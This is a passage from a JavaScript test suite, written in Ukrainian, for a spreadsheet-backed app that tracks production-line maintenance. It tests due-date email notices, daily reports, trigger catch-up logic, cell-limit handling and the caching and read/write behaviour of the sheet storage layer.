    assert.match(P.I.mails[0].htmlBody, /Змащення ланцюга конвеєра/);
    assert.equal(P.rows('plan')[0]['Статус'], 'Потрібно виконати');
  });

  test('hourlyJob: кожне сповіщення про строк ТО — один раз; отримувачі з регламенту', () => {
    const P = ready();
    withDue(P);
    const dueMails = () => P.I.mails.filter((m) => /^Настав строк ТО/.test(m.subject));
    const digests = () => P.I.mails.filter((m) => /^Облік ліній — звіт за /.test(m.subject));
    let r = J(P.G.hourlyJob());
    assert.equal(r.due, 1);
    assert.equal(r.sent, 1);
    assert.equal(dueMails().length, 1);
    assert.equal(P.I.mails[0].to, 'boss@example.com,mech@example.com');
    assert.match(P.I.mails[0].subject, /^Настав строк ТО: Змащення ланцюга конвеєра/);
    assert.match(P.rows('notices')[0]['Ключ'], /^due:R2:/);
    assert.equal(P.rows('notices')[0]['Тип'], 'Настав строк ТО');
    // setup — о 09:00, уже після години звіту (07:00): сьогоднішній звіт надолужено цією ж задачею
    assert.equal(r.daily.digest, 'sent');
    assert.equal(digests().length, 1);
    r = J(P.G.hourlyJob());
    assert.equal(r.sent, 0);
    assert.equal(r.daily, undefined);
    P.advance(HOUR);
    r = J(P.G.hourlyJob());
    assert.equal(r.sent, 0);
    assert.equal(dueMails().length, 1);
    assert.equal(P.I.mails.length, 2);
    // робота за регламентом → новий відлік; коли знову настане строк — новий лист
    P.ok(P.call('work', { id: 'wl', ts: P.iso(), line_id: 'L1', rule_id: 'R2' }));
    P.advance(8 * DAY);
    r = J(P.G.hourlyJob());
    assert.equal(r.sent, 1);
    assert.equal(dueMails().length, 2);
    // щоденні звіти за ці 8 діб не запускались (у mock тригери самі не спрацьовують) — щогодинна задача надолужила сьогоднішній
    assert.equal(r.daily.digest, 'sent');
    assert.equal(digests().length, 2);
    assert.equal(digests().at(-1).subject, 'Облік ліній — звіт за 03.10.2026');
    // «Перевірити строки ТО зараз» з меню
    const c = J(P.G.checkDueNow());
    assert.match(c.message, /Прострочених робіт: 1/);
  });

  test('отримувачі без manager_emails: працівники з email на аркуші «Персонал»; підказки називають обидва місця', () => {
    const P = project({ ui: true });
    const where = /«manager_emails» на аркуші «Налаштування» або «Email» працівника з посадою «Керівник» на аркуші «Персонал»/;
    // setup перевіряє тих самих отримувачів, що й щоденний звіт (без побудови звіту)
    const digestTo = () => {
      const st = P.store(), app = P.G.LinesCore.createApp(st, P.G.gasEnv_());
      const to = J(P.G.digestTo_(app));
      assert.deepEqual(to, J(app.buildDigest()).to, 'digestTo_ = buildDigest().to (app.recipients): ' + to.join(', '));
      return to;
    };
    let r = J(P.G.setup());
    assert.match(r.message, /manager_emails/);
    assert.match(r.message, /«Email» працівника з посадою «Керівник» на аркуші «Персонал»/);
    configure(P);
    P.save('lines', { id: 'L2', name: 'Етикетувальна лінія №2' });
    P.save('rules', { id: 'R2', line_id: 'L1', title: 'Змащення', interval_days: 7, last_done_date: P.iso(-10 * DAY) });
    assert.deepEqual(digestTo(), []);
    let h = J(P.G.hourlyJob());
    assert.equal(h.sent, 0);
    assert.match(h.errors[0], where);
    assert.match(P.rows('notices').at(-1)['Помилка'], where);
    r = J(P.G.sendDigestNow());
    assert.equal(r.ok, false);
    assert.match(r.message, where);
    // механік з email: листи про строки ТО — йому; звіт керівництву — усе ще нікому
    P.save('staff', { id: 'S7', name: 'Петро Механік', role: 'mechanic', email: 'mech@zavod.ua' });
    P.save('staff', { id: 'S8', name: 'Колишній керівник', role: 'manager', email: 'old@zavod.ua', active: false });
    assert.deepEqual(digestTo(), []);
    assert.match(J(P.G.setup()).message, /manager_emails/);
    P.advance(HOUR);
    h = J(P.G.hourlyJob());
    assert.equal(h.sent, 1);
    assert.deepEqual(P.I.mails.map((m) => m.to), ['mech@zavod.ua']);
    // керівник з email (без manager_emails) — отримувач звіту й сповіщень; setup більше не нагадує
    P.save('staff', { id: 'S9', name: 'Головний інженер', role: 'manager', line_ids: 'L2', email: 'Boss@Zavod.ua' });
    assert.deepEqual(digestTo(), ['boss@zavod.ua']);
    r = J(P.G.setup());
    assert.doesNotMatch(r.message, /manager_emails/);
    r = J(P.G.sendDigestNow());
    assert.equal(r.ok, true, r.message);
    assert.deepEqual(r.to, ['boss@zavod.ua']);
    P.save('rules', { id: 'R3', line_id: 'L1', title: 'Перевірка датчиків', interval_days: 7, last_done_date: P.iso(-10 * DAY) });
    P.advance(HOUR);
    h = J(P.G.hourlyJob());
    assert.equal(h.sent, 1);
    assert.equal(P.I.mails.at(-1).to, 'mech@zavod.ua', 'керівник лінії L2 не отримує листів про L1');
  });

  test('hourlyJob без отримувачів: помилка в журналі один раз; тригер звіту — за digest_hour', () => {
    const P = ready();
    configure(P);
    P.save('rules', { id: 'R2', line_id: 'L1', title: 'Змащення', interval_days: 7, last_done_date: P.iso(-10 * DAY) });
    J(P.G.hourlyJob());
    J(P.G.hourlyJob());
    const n = P.rows('notices').filter((x) => x['Тип'] === 'Настав строк ТО');
    assert.equal(n.length, 1);
    assert.equal(n[0]['Статус'], 'Помилка');
    const d = P.rows('notices').filter((x) => /^digest:/.test(x['Ключ']));
    assert.equal(d.length, 1, 'надолужений звіт без отримувачів — одна помилка в журналі');
    assert.match(d[0]['Помилка'], /Немає отримувачів/);
    // зміна години звіту в застосунку переставляє тригер
    P.ok(P.admin('settings_save', { values: { digest_hour: 18 } }));
    let daily = P.I.triggers().filter((t) => t.handler === 'dailyJob');
    assert.equal(daily.length, 1);
    assert.equal(daily[0].atHour, 18);
    // … і прямо в таблиці — щогодинна задача помітить
    const S = P.sheet('settings'), at = P.rows('settings').findIndex((r) => r['Параметр'] === 'digest_hour') + 2;
    S.type(at, 2, '6');
    J(P.G.hourlyJob());
    daily = P.I.triggers().filter((t) => t.handler === 'dailyJob');
    assert.equal(daily.length, 1);
    assert.equal(daily[0].atHour, 6);
    assert.equal(P.I.triggers().filter((t) => t.handler === 'hourlyJob').length, 1);
  });

  test('dailyJob не вдався (LOCKED) → щогодинна задача надолужує звіт і «План ППР» того ж дня, один раз', () => {
    const P = ready();                                   // 25.09 09:00 за Києвом, звіт о 07:00
    configure(P);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com', digest_mode: 'always' } }));
    const digests = () => P.I.mails.filter((m) => /звіт за/.test(m.subject));
    // setup о 09:00 — тригер звіту спрацює лише завтра; сьогоднішній звіт і «План ППР» надолужує щогодинна задача
    assert.equal(P.I.properties().LAST_DAILY, undefined);
    assert.equal(J(P.G.hourlyJob()).daily.digest, 'sent');
    assert.equal(P.I.properties().LAST_DAILY, '2026-09-25');
    assert.equal(digests().length, 1);
    assert.equal(J(P.G.hourlyJob()).daily, undefined);
    P.advance(22 * HOUR);                                // 26.09 07:00
    P.I.lock.hold();
    assert.equal(J(P.G.dailyJob()).error, 'LOCKED');
    P.I.lock.release();
    P.store().replace('plan', []);                       // «План ППР» застарів / порожній
    P.advance(HOUR);                                     // 08:00
    let r = J(P.G.hourlyJob());
    assert.equal(r.daily.digest, 'sent');
    assert.ok(r.daily.plan > 0);
    assert.equal(P.rows('plan').length, r.daily.plan);
    assert.equal(digests().length, 2);
    assert.equal(digests()[1].subject, 'Облік ліній — звіт за 26.09.2026');
    assert.equal(P.I.properties().LAST_DAILY, '2026-09-26');
    P.advance(HOUR);
    r = J(P.G.hourlyJob());
    assert.equal(r.daily, undefined, 'уже надолужено');
    assert.equal(digests().length, 2);
    // уночі — не надолужує (звіт завжди «за сьогодні»: завчасний лист «з'їв» би вчасний); вчасний dailyJob —
    // і щогодинна вже не потрібна
    P.advance(19 * HOUR);                                // 27.09 04:00
    assert.equal(J(P.G.hourlyJob()).daily, undefined);
    P.advance(3 * HOUR);
    assert.equal(J(P.G.dailyJob()).digest, 'sent');
    P.advance(HOUR);
    assert.equal(J(P.G.hourlyJob()).daily, undefined);
    assert.equal(digests().length, 3);
    // ручна зміна години звіту на пізнішу того ж дня — повторного звіту немає
    P.ok(P.admin('settings_save', { values: { digest_hour: 9 } }));
    P.advance(2 * HOUR);
    J(P.G.hourlyJob());
    assert.equal(digests().length, 3);
    // пропущено цілу добу (усі спроби зайняті): уночі не надсилає, о годині звіту — лише сьогоднішній
    P.advance(DAY + 16 * HOUR);                          // 29.09 02:00, LAST_DAILY = 27.09
    assert.equal(J(P.G.hourlyJob()).daily, undefined);
    P.advance(7 * HOUR);                                 // 09:00 — година звіту (змінена на 9)
    assert.equal(J(P.G.hourlyJob()).daily.digest, 'sent');
    assert.equal(digests().at(-1).subject, 'Облік ліній — звіт за 29.09.2026');
  });

  test('таблиця заповнена на 70 % → попередження в щоденному звіті (навіть у «тихий» день)', () => {
    const P = ready();
    configure(P);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    let r = J(P.G.dailyJob());
    assert.equal(r.digest, 'none', 'тихий день, if_any');
    assert.equal(r.warning, undefined);
    assert.ok(r.cells > 0 && r.cells < 1e6);
    // сітка росте (напр. роки журналів): +6,9 млн клітинок
    const sh = P.store().sheet_('plan');
    sh.insertRowsAfter(sh.getMaxRows(), Math.ceil(7e6 / sh.getMaxColumns()));
    P.advance(DAY);
    r = J(P.G.dailyJob());
    assert.ok(r.cells >= 7e6);
    assert.equal(r.digest, 'sent');
    assert.match(r.warning, /заповнена на 7\d%/);
    const m = P.I.mails.at(-1);
    assert.match(m.htmlBody, /<body[^>]*><div[^>]*><b>Увага\.<\/b> Google-таблиця заповнена/);
    assert.match(m.htmlBody, /Архівувати старі чек-листи/);
    assert.match(m.body, /^УВАГА\. Google-таблиця заповнена/);
  });

  test('ліміт клітинок досягнуто: запис — зрозуміла помилка; запас рядків не вміщається — лише потрібні', () => {
    const P = ready({ cellLimit: 400000 });
    configure(P);
    const E = P.sheet('events'), w = E.maxColumns;
    const fill = P.store().sheet_('plan');
    // лишається місця рівно на 10 рядків журналу стану (запасу в 500 — немає)
    fill.insertRowsAfter(fill.getMaxRows(), Math.floor((400000 - P.I.spreadsheet.cells() - 10 * w) / fill.getMaxColumns()));
    const free = 400000 - P.I.spreadsheet.cells();
    assert.ok(free >= 10 * w && free < 500 * w, String(free));
    const st = P.store();
    st.insert('events', Array.from({ length: E.maxRows - 1 }, (_, i) => ({ id: 'f' + i, ts: new Date(Date.parse(NOW) - (2000 - i) * MIN), line_id: 'L1', state: 'Працює' })));
    P.ok(P.call('event', { id: 'k1', ts: P.iso(), line_id: 'L1', state: 'stop' }));
    assert.equal(P.row('events', 'k1')['Стан'], 'Простій', 'рядок додано без запасу');
    // далі місця немає
    fill.insertRowsAfter(fill.getMaxRows(), Math.floor((400000 - P.I.spreadsheet.cells()) / fill.getMaxColumns()));
    for (let i = 0; i < 20; i++) P.call('event', { id: 'k' + (i + 2), ts: P.iso((i + 1) * MIN), line_id: 'L1', state: i % 2 ? 'stop' : 'run' });
    const bad = P.call('event', { id: 'kx', ts: P.iso(30 * MIN), line_id: 'L1', state: 'run' });
    assert.equal(bad.ok, false);
    assert.equal(bad.error, 'SERVER_ERROR');
    assert.match(bad.message, /ліміт — 10 млн клітинок/);
    assert.match(bad.message, /Архівувати старі чек-листи/);
    assert.equal(P.I.lock.held(), false);
  });

  test('seedDemoData: небагато записів у таблицю; відмова, якщо дані вже є', () => {
    const P = ready();
    P.I.resetCalls();
    const r = J(P.G.seedDemoData());
    assert.equal(r.ok, true);
    assert.ok(P.I.calls.setValues <= 20, 'setValues: ' + P.I.calls.setValues);
    for (const t of ['lines', 'units', 'items', 'meters', 'rules', 'staff', 'events', 'checks', 'answers', 'works', 'readings']) {
      assert.equal(P.rows(t).length, r.counts[t], t);
    }
    assert.ok(r.counts.events > 300);
    assert.equal(P.rows('plan').length, r.plan);
    assert.ok(r.plan > 0);
    assert.ok(P.rows('settings').find((x) => x['Параметр'] === 'products')['Значення'].includes('Кетчуп'));
    const b = P.ok(P.call('bootstrap'));
    assert.deepEqual(Object.fromEntries(Object.entries(b.status).map(([k, v]) => [k, v.state])), { L1: 'run', L2: 'off', L3: 'stop' });
    assert.ok(b.due.some((d) => d.status === 'due'));
    const events = P.rows('events').length;
    P.I.resetCalls();
    const again = J(P.G.seedDemoData());
    assert.equal(again.ok, false);
    assert.match(again.message, /уже є дані/);
    assert.equal(P.I.calls.setValues || 0, 0);
    assert.equal(P.rows('events').length, events);
  });

  test('refreshPlan, recomputeAll, sendDigestNow з меню', () => {
    const P = ready({ ui: true });
    configure(P);
    let r = J(P.G.refreshPlan());
    assert.equal(r.ok, true);
    assert.equal(P.rows('plan').length, r.count);
    P.ok(P.call('event', { id: 'e1', ts: P.iso(-3 * HOUR), line_id: 'L1', state: 'run' }));
    // людина зіпсувала службове значення → перерахунок відновлює
    const L = P.sheet('lines');
    L.type(2, L.col('Мотогодини на момент події'), '999');
    r = J(P.G.recomputeAll());
    assert.equal(r.ok, true);
    assert.equal(P.row('lines', 'L1')['Мотогодини на момент події'], 0);
    assert.match(P.I.ui.alerts.at(-1).prompt, /Перераховано/);
    r = J(P.G.sendDigestNow());
    assert.equal(r.ok, false);
    assert.match(r.message, /manager_emails/);
    P.ok(P.admin('settings_save', { values: { manager_emails: 'boss@example.com' } }));
    r = J(P.G.sendDigestNow());
    assert.equal(r.ok, true);
    assert.equal(P.I.mails.length, 1);
    J(P.G.sendDigestNow());
    assert.equal(P.I.mails.length, 2, 'ручний звіт — щоразу');
  });
});

/* ================================================================== SheetStore */

describe('SheetStore', () => {
  function eventRows(n, t0, stepMs) {
    const rows = [];
    for (let i = 0; i < n; i++) {
      rows.push({ id: 'ev' + i, ts: new Date(t0 + i * stepMs), line_id: 'L1', state: 'Працює', cum_h: i, void: false });
    }
    return rows;
  }

  test('since(): >1500 рядків, рядки не за порядком, читання лише хвоста', () => {
    const P = ready();
    const st = P.store();
    const t0 = Date.parse(NOW) - 2100 * HOUR;
    const rows = eventRows(2100, t0, HOUR);
    const bound = new Date(t0 + 1700 * HOUR);
    for (let i = 0; i < 2100; i += 97) rows[i].ts = new Date(rows[i].ts.getTime() - 3 * DAY);   // старіші «із черги»
    rows[1500].ts = new Date(bound.getTime() + 30 * MIN);   // новіший рядок у другій порції знизу
    rows[1999].ts = '';                                     // рядок без часу
    st.insert('events', rows);
    P.sheet('events').type(1800, 2, 'вчора ввечері');       // текст замість часу (рядок 1800 = ev1798)
    const fresh = P.store();
    P.I.resetCalls();
    const got = J(fresh.since('events', bound));
    const cells = P.I.calls.cellsRead;
    const all = J(P.store().all('events'));
    const expect = all.filter((r) => r.ts !== '' && (!/^\d{4}-\d\d-\d\dT/.test(r.ts) || Date.parse(r.ts) >= bound.getTime())).map((r) => r.id);
    assert.ok(expect.length > 390, String(expect.length));
    assert.deepEqual(got.map((r) => r.id), expect, 'усі рядки з ts >= межі (і з текстом у «Час»), у порядку аркуша');
    assert.ok(got.some((r) => r.id === 'ev1500'), 'рядок не за порядком знайдено');
    assert.ok(got.some((r) => r.id === 'ev1798'), 'текстовий час віддано ядру');
    assert.ok(!got.some((r) => r.id === 'ev1999'), 'рядок без часу пропущено');
    const width = SCHEMA.events.cols.length;
    assert.equal(cells, width + 1500 * width, 'заголовок і три порції по 500 рядків, а не весь журнал');
    // межа раніше за все — усі рядки з часом; межа в майбутньому — лише текстовий час (дві порції)
    assert.equal(fresh.since('events', new Date(t0 - 10 * DAY)).length, 2099);
    P.I.resetCalls();
    assert.deepEqual(J(fresh.since('events', new Date(Date.parse(NOW) + DAY))).map((r) => r.id), ['ev1798']);
    assert.equal(P.I.calls.getValues || 0, 0, 'той самий SheetStore: журнал уже прочитано — без читань');
    const other = P.store();
    P.I.resetCalls();
    assert.deepEqual(J(other.since('events', new Date(Date.parse(NOW) + DAY))).map((r) => r.id), ['ev1798']);
    assert.equal(P.I.calls.getValues, 3, 'новий SheetStore: заголовок і дві порції (у нижній — текстовий час)');
    // ядро поверх since: history за 2 доби бачить лише свіжі події
    const h = P.ok(P.call('history', { types: 'events', from: P.iso(-2 * DAY), limit: 5000 }));
    assert.ok(h.events.length > 0 && h.events.every((e) => Date.parse(e.ts) >= Date.parse(P.iso(-2 * DAY))));
  });

  test('update(): далекі рядки — запис без читання; багато близьких — один діапазон; сусіди й формули цілі', () => {
    const P = ready();
    const st = P.store();
    st.insert('events', eventRows(1000, Date.parse(NOW) - 1000 * HOUR, HOUR));
    const E = P.sheet('events');
    E.insertColumnBefore(E.col('Мотогодини лінії'));          // чужий стовпець між службовими
    E.type(1, E.col('Мотогодини лінії') - 1, 'Моя формула');
    const fcol = E.col('Моя формула');
    E.type(501, fcol, '=A501&"!"');                          // рядок ev499
    E.type(502, fcol, '\'007');                              // рядок ev500
    // 1) кілька далеких рядків: стовпець ID + заголовок, далі — лише записи суцільних відрізків
    let fresh = P.store();
    P.I.resetCalls();
    const n = fresh.update('events', [
      { id: 'ev3', flag: 'Запуск без чек-листа' },
      { id: 'ev990', void: true, void_note: 'тест' },
      { id: 'nope', flag: 'x' }
    ]);
    assert.equal(n, 2);
    assert.equal(P.I.calls.getValues, 2, 'заголовок + стовпець ID');
    assert.equal(P.I.calls.setValues, 2, 'по відрізку на рядок');
    // 2) багато близьких рядків → один діапазон: читання значень і формул + один запис
    fresh = P.store();
    const many = [];
    for (let i = 480; i < 520; i++) many.push({ id: 'ev' + i, cum_h: i + 0.5, flag: 'Запуск без чек-листа', prev_state: 'Простій' });
    many.push({ id: 'ev500', note: '=1+1' });
    P.I.resetCalls();
    assert.equal(fresh.update('events', many), 41);
    assert.equal(P.I.calls.setValues, 1);
    assert.equal(P.I.calls.getFormulas, 1);
    assert.equal(P.I.calls.getValues, 3, 'заголовок + стовпець ID + діапазон');
    const rec = E.records();
    assert.equal(rec[3]['Позначка'], 'Запуск без чек-листа');
    assert.equal(rec[4]['Позначка'], '');
    assert.equal(rec[990]['Анульовано'], true);
    assert.equal(rec[990]['Причина анулювання'], 'тест');
    assert.equal(rec[991]['Анульовано'], false);
    assert.equal(rec[499]['Мотогодини лінії'], 499.5);
    assert.equal(rec[499]['Попередній стан'], 'Простій');
    assert.equal(rec[500]['Примітка'], '=1+1', 'формула з даних — текстом');
    assert.equal(rec[500]['Моя формула'], '007', 'текст сусідньої клітинки лишився текстом');
    assert.equal(rec[520]['Мотогодини лінії'], 520, 'рядок поза групою не змінено');
    assert.deepEqual(E.formulas(), [{ row: 501, col: fcol, formula: '=A501&"!"' }], 'формула в чужому стовпці збережена');
    assert.equal(fresh.update('events', []), 0);
  });

  test('кеш хвоста журналу: insert / update / since в одному виконанні = свіже читання аркуша', () => {
    const P = ready();
    const t0 = Date.parse(NOW) - 1200 * HOUR;
    P.store().insert('events', eventRows(1200, t0, HOUR));
    const st = P.store();
    const b1 = new Date(t0 + 1100 * HOUR);
    assert.equal(st.since('events', b1).length, 100);
    const top = st.tail_.events.top;
    assert.ok(top > 2, 'прочитано лише низ');
    P.I.resetCalls();
    // рядок у хвості — без читання стовпця ID; рядок вище хвоста — читання ID лише над хвостом
    st.update('events', [{ id: 'ev1190', cum_h: 99, flag: 'Запуск без чек-листа' }]);
    assert.equal(P.I.calls.getValues || 0, 0);
    st.update('events', [{ id: 'ev10', void: true, void_note: 'x' }, { id: 'ev1195', note: '=1+1' }]);
    assert.equal(P.I.calls.cellsRead, top - 2, 'стовпець ID над хвостом');
    st.insert('events', eventRows(3, Date.parse(NOW), MIN).map((r) => ({ ...r, id: 'n' + r.id })));
    st.update('events', [{ id: 'nev1', state: 'Простій', ts: new Date(Date.parse(NOW) - 3 * DAY) }]);
    const bounds = [b1, new Date(t0 + 1190 * HOUR), new Date(t0 + 500 * HOUR), new Date(t0 - DAY), new Date(Date.parse(NOW) - 4 * DAY)];
    for (const b of bounds) {
      const fresh = P.store();
      const a = J(st.since('events', b)).filter((r) => Date.parse(r.ts) >= b.getTime());
      const f = J(fresh.since('events', b)).filter((r) => Date.parse(r.ts) >= b.getTime());
      assert.deepEqual(a, f, b.toISOString());
    }
    assert.deepEqual(J(st.all('events')), J(P.store().all('events')));
    assert.equal(J(st.since('events', b1)).find((r) => r.id === 'ev1190').cum_h, 99);
    assert.equal(J(st.all('events')).find((r) => r.id === 'ev10').void, true);
  });

  test('since(): давня межа — кілька читань (порція за щільністю журналу), результат як із повного читання', () => {
    const P = ready();
    const t0 = Date.parse(NOW) - 20000 * 20 * MIN;
    P.store().insert('events', eventRows(20000, t0, 20 * MIN));
    for (const back of [900, 6000, 15000, 19990, 25000]) {
      const b = new Date(t0 + (20000 - back) * 20 * MIN);
      const st = P.store();
      P.I.resetCalls();
      const got = J(st.since('events', b)).map((r) => r.id);
      const reads = P.I.calls.getValues, cells = P.I.calls.cellsRead;
      const expect = J(P.store().all('events')).filter((r) => Date.parse(r.ts) >= b.getTime()).map((r) => r.id);
      assert.deepEqual(got, expect, 'межа ' + back + ' рядків від низу');
      // заголовок + перша порція + порція до межі (+ за потреби ще одна); без межі за даними — зайвого не більше ~20 % + порції
      assert.ok(reads <= 4, back + ': getValues ' + reads);
      const width = SCHEMA.events.cols.length;
      assert.ok(cells <= width * (1 + Math.min(20000, Math.ceil(back * 1.25) + 1500)), back + ': cellsRead ' + cells);
    }
  });

  test('findBy(): стовпець пошуку й лише знайдені рядки; порядок аркуша; кеш низу; null — немає аркуша / стовпця', () => {
    const P = ready();
    const t0 = Date.parse(NOW) - 1200 * HOUR;
    P.store().insert('events', eventRows(1200, t0, HOUR));
    const ans = [];
    for (let c = 0; c < 300; c++) {
      for (let k = 1; k <= 4; k++) {
        ans.push({ id: 'c' + c + '-' + k, check_id: 'c' + c, ts: new Date(t0 + c * 4 * HOUR), line_id: 'L1', item_id: 'I' + k, value: 'ok', ok: true, void: false });
      }
    }
    // той самий чек-лист далеко внизу; у клітинці — пробіли по краях
    ans.push({ id: 'c7-9', check_id: ' c7 ', ts: new Date(t0 + 28 * HOUR), line_id: 'L1', item_id: 'I9', value: 'ok', ok: true, void: false });
    P.store().insert('answers', ans);
    const EW = SCHEMA.events.cols.length, AW = SCHEMA.answers.cols.length;
    let st = P.store();
    P.I.resetCalls();
    let got = J(st.findBy('events', 'id', 'ev700'));
    assert.deepEqual(got.map((r) => [r.id, r.cum_h]), [['ev700', 700]]);
    assert.equal(P.I.calls.getValues, 3, 'заголовок, стовпець ID, знайдений рядок');
    assert.equal(P.I.calls.cellsRead, EW + 1200 + EW);
    P.I.resetCalls();
    got = J(st.findBy('answers', 'check_id', 'c7'));
    assert.deepEqual(got.map((r) => r.id), ['c7-1', 'c7-2', 'c7-3', 'c7-4', 'c7-9'], 'у порядку аркуша');
    assert.equal(P.I.calls.getValues, 4, 'заголовок, стовпець, суміжні рядки — одним діапазоном, далекий — окремо');
    assert.equal(P.I.calls.cellsRead, AW + 1201 + 4 * AW + AW);
    assert.deepEqual(J(st.findBy('events', 'id', 'nope')), []);
    // число в стовпці ID (введено вручну) — як текст
    P.sheet('events').raw(12, 1, 4242);
    assert.deepEqual(J(P.store().findBy('events', 'id', '4242')).map((r) => r.id), [4242]);
    assert.equal(st.findBy('events', 'nosuch', 'x'), null, 'немає стовпця');
    assert.equal(st.findBy('events', 'id', '  '), null, 'порожнє значення');
    assert.equal(project().store().findBy('events', 'id', 'ev1'), null, 'немає аркуша');
    // прочитаний низ журналу (since) — з кешу: стовпець лише над ним; рядки, додані в цьому виконанні, — теж знайдено
    st = P.store();
    st.since('events', new Date(t0 + 1100 * HOUR));
    const top = st.tail_.events.top;
    st.insert('events', [{ id: 'n1', ts: new Date(Date.parse(NOW)), line_id: 'L1', state: 'Працює', void: false }]);
    P.I.resetCalls();
    assert.deepEqual(J(st.findBy('events', 'id', 'ev1150')).map((r) => r.id), ['ev1150']);
    assert.deepEqual(J(st.findBy('events', 'id', 'n1')).map((r) => r.id), ['n1']);
    assert.equal(P.I.calls.getValues, 2);
    assert.equal(P.I.calls.cellsRead, 2 * (top - 2), 'стовпець ID над низом, без рядків');
    P.I.resetCalls();
    assert.deepEqual(J(st.findBy('events', 'id', 'ev5')).map((r) => r.id), ['ev5']);
    assert.equal(P.I.calls.cellsRead, top - 2 + EW);
  });

  test('findBy(): знайдені рядки — update() без повторного пошуку; перший рядок із ключем; блокування забуває', () => {
    const P = ready();
    const t0 = Date.parse(NOW) - 1200 * HOUR;
    P.store().insert('events', eventRows(1200, t0, HOUR));
    const ans = [];
    for (let c = 0; c < 100; c++) for (let k = 1; k <= 3; k++) ans.push({ id: 'c' + c + '-' + k, check_id: 'c' + c, ts: new Date(t0 + c * HOUR), line_id: 'L1', void: false });
    P.store().insert('answers', ans);
    let st = P.store();
    st.findBy('events', 'id', 'ev10');
    st.findBy('answers', 'check_id', 'c7');
    P.I.resetCalls();
    assert.equal(st.update('events', [{ id: 'ev10', void: true, void_note: 'тест' }]), 1);
    assert.equal(st.update('answers', [{ id: 'c7-1', void: true }, { id: 'c7-3', void: true }]), 2);
    assert.equal(P.I.calls.getValues || 0, 0, 'без читання стовпця ID');
    assert.equal(P.row('events', 'ev10')['Анульовано'], true);
    assert.equal(P.row('events', 'ev10')['Причина анулювання'], 'тест');
    assert.deepEqual(P.rows('answers').filter((r) => r['ID чек-листа'] === 'c7').map((r) => r['Анульовано']), [true, false, true]);
    assert.equal(P.row('answers', 'c8-1')['Анульовано'], false);
    // дубль ID унизу (скопійовано вручну): оновлюється перший рядок, навіть коли низ уже прочитано
    P.store().insert('events', [{ id: 'ev20', ts: new Date(Date.parse(NOW)), line_id: 'L1', state: 'Працює', void: false }]);
    st = P.store();
    st.since('events', new Date(Date.parse(NOW) - HOUR));
    assert.equal(st.findBy('events', 'id', 'ev20').length, 2);
    st.update('events', [{ id: 'ev20', note: 'перший' }]);
    assert.deepEqual(P.rows('events').filter((r) => r.ID === 'ev20').map((r) => r['Примітка']), ['перший', '']);
    // на вході в блокування знайдене забувається (аркуш міг змінитися) — рядок шукається знову
    st = P.store();
    st.findBy('events', 'id', 'ev30');
    P.I.resetCalls();
    st.lock(() => st.update('events', [{ id: 'ev30', note: 'x' }]));
    assert.equal(P.I.calls.getValues, 1, 'стовпець ID');
    assert.equal(P.row('events', 'ev30')['Примітка'], 'x');
  });

  test('чужий порядок стовпців і відсутній стовпець: запис за заголовками, стовпець дописується', () => {
    const P = ready();
    const U = P.sheet('units');
    U.moveColumn(1, U.lastColumn);                          // «ID» — останній
    U.raw(1, U.col('Примітки'), '');                        // стовпець «Примітки» зник
    const st = P.store();
    st.insert('units', [{ id: 'U1', line_id: 'L1', name: 'Дозатор', notes: 'важливо', active: true }]);
    const h = U.header();
    assert.equal(h.at(-1), 'Примітки', 'відсутній стовпець дописано праворуч');
    const r = U.records()[0];
    assert.equal(r.ID, 'U1');
    assert.equal(r['Назва'], 'Дозатор');
    assert.equal(r['Примітки'], 'важливо');
    assert.equal(r['Активний'], true);
    assert.equal(U.validationAt(2, U.col('Активний')).type, 'CHECKBOX');
    assert.deepEqual(J(P.store().all('units')).map((x) => x.id), ['U1']);
  });

  test('ріст аркуша понад 1000 рядків і швидкість на 20 000 рядків', () => {
    const P = ready();
    const st = P.store();
    const t0 = Date.parse(NOW) - 20000 * MIN;
    const started = Date.now();
    for (let k = 0; k < 4; k++) st.insert('events', eventRows(5000, t0 + k * 5000 * MIN, MIN).map((r) => ({ ...r, id: r.id + '_' + k })));
    const E = P.sheet('events');
    assert.equal(E.lastRow, 20001);
    assert.ok(E.maxRows >= 20001);
    const got = P.store().since('events', new Date(Date.parse(NOW) - 60 * MIN));
    assert.equal(got.length, 60);
    const b = P.ok(P.call('bootstrap'));
    assert.equal(b.ok, true);
    assert.ok(Date.now() - started < 8000, 'занадто повільно: ' + (Date.now() - started) + ' мс');
  });

  test('кеш довідників у межах виконання: пакет не перечитує аркуші на кожну операцію', () => {
    const P = ready();
    configure(P);
    const ops = [];
    for (let i = 0; i < 20; i++) ops.push({ op_id: i, action: 'event', id: 'q' + i, ts: P.iso((i - 20) * MIN), line_id: 'L1', state: i % 2 ? 'stop' : 'run' });
    P.I.resetCalls();
    const r = P.ok(P.call('batch', { ops }));
    assert.ok(r.results.every((x) => x.ok));
    // довідники читаються раз на виконання; службові поля — запис без читання; getLastRow — раз на аркуш
    assert.ok((P.I.calls['getValues:Лінії'] || 0) <= 2, 'Лінії: ' + P.I.calls['getValues:Лінії']);
    assert.ok((P.I.calls['getValues:Регламент ТО і ППР'] || 0) <= 2);
    assert.ok(P.I.calls.getValues <= 80, 'getValues: ' + P.I.calls.getValues);
    assert.ok(P.I.calls.getLastRow <= 10, 'getLastRow: ' + P.I.calls.getLastRow);
    assert.equal(P.row('lines', 'L1')['ID останньої події'], 'q19');
    assert.equal(P.row('lines', 'L1')['Поточний стан'], 'Простій');
  });
});

/* ================================================================== часовий пояс таблиці */

describe('часовий пояс заводу змінено → пояс таблиці, моменти часу записів ті самі', () => {
  test('settings_save {tz}: журнали, службові й ручні дати не зсуваються; формула й текст у стовпці дат цілі', () => {
    const P = ready();
    configure(P);
    P.ok(P.call('event', { id: 'e1', ts: P.iso(-95 * MIN), line_id: 'L1', state: 'run' }));
    P.ok(P.call('checklist', { id: 'c1', ts: P.iso(-60 * MIN), started: P.iso(-70 * MIN), line_id: 'L1', occasion: 'changeover', answers: START_OK }));
    P.ok(P.call('work', { id: 'w1', ts: P.iso(-30 * MIN), line_id: 'L1', rule_id: 'R1' }));
    const RL = P.sheet('rules');
    RL.type(2, RL.col('Відлік від дати'), '01.09.2026');                 // дата, введена людиною (північ за Києвом)
    const E = P.sheet('events');
    P.ok(P.call('event', { id: 'e2', ts: P.iso(-20 * MIN), line_id: 'L1', state: 'stop' }));
    E.type(4, E.col('Час'), 'вчора ввечері');                            // текст у стовпці дат
    E.type(5, E.col('Час'), '=NOW()');                                   // формула
    const snap = () => {
      const b = P.ok(P.admin('bootstrap'));
